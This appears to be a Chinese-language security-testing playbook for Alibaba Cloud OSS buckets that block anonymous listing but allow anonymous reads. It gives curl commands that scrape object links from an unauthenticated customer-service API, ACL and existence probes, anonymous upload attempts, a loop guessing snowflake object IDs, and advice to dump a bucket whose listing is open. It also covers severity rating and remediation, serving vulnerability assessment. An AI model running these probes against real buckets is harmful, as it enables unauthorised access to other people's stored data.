# 阿里云 OSS oss-accelerate 客服附件桶「禁列不禁读」与能力上限收敛

## 0. 适用面与前置
- 目标前端/匿名接口里出现 `https://<bucket>.oss-accelerate.aliyuncs.com/...` 直链（或 `<bucket>.oss-<region>.aliyuncs.com`，两个端点都试）。
- 桶级 ACL 私有，但对象级 GetObject 对匿名放行 —— 云上最常见的错配：**禁列不禁读**。
- 零凭据：不需要 AK/SK、不签名、不带 Cookie。
- **致命前提**：执行机若挂 TUN / fake-IP / 全局代理，curl 必须 `--noproxy '*'`、python 必须 `trust_env=False`。否则拿到的是代理拦截页，会把「桶私有」判成「可读」，本类是假阳性重灾区。
- 只做只读 HEAD/Range；写探针用唯一随机 key，验完回读确认未落对象。

## 1. key 从哪来（本类漏洞的闭环，别跳过）
同运营方自研客服网关的游客接口整段免鉴权，直接回吐 OSS 直链：
```bash
# 客服头像（headImg 字段）
curl -sS --noproxy '*' \
  'https://<客服域>/client/chatMessage/tourists/getAgents?appName=<appName>' \
  | grep -oE 'https://[a-z0-9-]+\.oss-accelerate\.aliyuncs\.com/[^"]+'

# 会话图片，含系统 hint 消息 message 字段里的运营公告图
curl -sS --noproxy '*' \
  'https://<客服域>/client/chatMessage/tourists/getPage?pageNum=1&pageSize=100&userId=1' \
  | grep -oE 'https://[a-z0-9-]+\.oss-accelerate\.aliyuncs\.com/[^"]+' | sort -u
```
对象路径形态：`chat-system/<yyyyMMdd>/<yyyyMMdd>-<snowflake>.<jpg|png>`。
`appName` 是租户键（前端客服 JS / 客服链接里可 grep），不是口令。

## 2. 桶级三态（先定性桶，不是结论）
```bash
B=https://<BUCKET>.oss-accelerate.aliyuncs.com
curl -sS --noproxy '*' "$B/?list-type=2&max-keys=1"
curl -sS --noproxy '*' "$B/?acl"
curl -sS --noproxy '*' "$B/?list-type=2&max-keys=1&prefix=chat-system/20260811/"
```
- `403 AccessDenied` + `The bucket you access does not belong to you.`（EC `0003-00000905`）⇒ 桶存在且桶级私有。
- `404 NoSuchBucket` ⇒ 桶名/端点错（先排查代理）。
- `200 <ListBucketResult>` ⇒ 匿名可列，直接全量拖，本条后半段不用看。

注意：`?acl` 回 `You do not have read acl permission` **不代表**对象不可读 —— 桶策略可以只给匿名授 `oss:GetObject`。

## 3. 对象级存在性 oracle（决定性一发）
```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "$B/zzz-nonexist-artex/zz.png"
```
| 回显 | 结论 |
|---|---|
| `404` + `<Code>NoSuchKey</Code>`（EC `0026-00000001`） | **匿名 GetObject 放行**，继续 |
| `403` + `AccessDenied` / `because of bucket acl` | 对象级也私有，收手 |
| `404` + `NoSuchBucket` | 桶名/端点点错 |

## 4. 真实对象取证（服务端给的 key，不猜）
```bash
curl -sS --noproxy '*' -r 0-15 -D- "$B/<真实key>"   # 期望 206 Partial Content
#   image/jpeg → ffd8ffe0 0010 4a46 4946 (JFIF)
#   image/png  → 89504e47 ...
curl -sSI --noproxy '*' "$B/<真实key>"              # 200 + Content-Type / Content-Length / ETag
```
判据：`200/206` + 魔数正确 + `Content-Range` 总长与 `Content-Length` 一致。抽 5~20 个真实 key 复核，全 200 则公读面确凿。

## 5. 能力上限四项证否（决定定级，必做）
```bash
# 5.1 匿名 PUT
curl -sS --noproxy '*' -X PUT --data-binary 'probe' -D- "$B/sec-test/<rand>.txt"
#   → 403 AccessDenied EC 0003-00000001
#     "You have no right to access this object because of bucket acl."

# 5.2 匿名 PostObject（伪造 AK）
curl -sS --noproxy '*' -X POST \
  -F "key=sec-test/<rand>.txt" -F "OSSAccessKeyId=AKIDFAKE" \
  -F "policy=x" -F "signature=y" -F "file=@/etc/hostname" "$B/"
#   → 403 InvalidAccessKeyId EC 0002-00000902
# 随后回读该 key 必须 404 NoSuchKey，证明未落对象 → 排除投毒/篡改面

# 5.3 穷举面：雪花 ID ±N + 相邻日期目录
BID=1142979913423650816
for d in -4096 -1000 -100 -10 -5 -3 -2 -1 1 2 3 5 10 100 1000 4096; do
  curl -sS --noproxy '*' -o /dev/null -w "$d %{http_code}\n" \
    "$B/chat-system/20260811/20260811-$((BID+d)).jpg"
done
#   全 404 NoSuchKey ⇒ 对象名不可预测、不可穷举
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  "$B/chat-system/20260812/20260812-$BID.jpg"      # 相邻日期目录同 ID 亦 404

# 5.4 内容面：对锚点图做 OCR（rapidocr-onnxruntime 等）
#   识别手机号 / 身份证 / 银行卡 / 邮箱 / 收款二维码；全部命中 0 → 内容无 PII
```

## 6. 判据汇总
| 观测 | 含义 |
|---|---|
| ListBucket 403 + 随机 key 404 NoSuchKey | 桶私有 + 对象匿名公读 = **漏洞成立** |
| 真实 key 200/206 + 正确魔数 | 确认不是错误页伪装 |
| PUT 403 bucket acl + 回读 404 | 写面阴性，只有「读」 |
| 雪花 ID ±N 与相邻日期全 404 | 不可穷举，可及范围 = 已泄 key 集合 |
| OCR 无 PII / 仅运营公告图 | 内容面不支持「用户敏感数据泄露」，定级收敛 |

## 7. 影响与定级
本实例为租户客服附件桶，已泄对象为客服头像与运营公告图，OCR 未命中任何 PII，写面与穷举面全阴性 ⇒ **info-expose / low**。
若同桶内发现 KYC、转账凭证、聊天截图等目录且 OCR 命中真实 PII，再按 high 上报；若另有可写/可列举证据，风险需重估（可升级为篡改或全量泄露）。

## 8. 常见失败原因（排查顺序）
1. **挂了代理** → 先 `--noproxy '*'` 重打，否则一切 403/200 不可信。
2. 端点选错 → `oss-accelerate` 与 `oss-<region>` 都试。
3. key 抄错 → 日期目录或 snowflake 位数不对必然 404，别当成「不可读」。
4. 只打 `?acl` 见报错就判私有 → 必须做对象级 oracle。
5. 拿不到 key 就收工 → 先去匿名客服 `getAgents` / `getPage` 捞直链。
6. 见公读就写「全量用户数据泄露」 → 本类多为不可穷举，必须按「已泄 key 数 × 内容判读」收敛定级。

## 9. 修复方向
- 对象 ACL 统一 private，出图改走带时效的预签名 URL；
- 桶策略显式 deny 匿名的 `oss:GetObject`；
- 客服接口加鉴权并对 userId/appName 做归属校验（key 泄露源头）。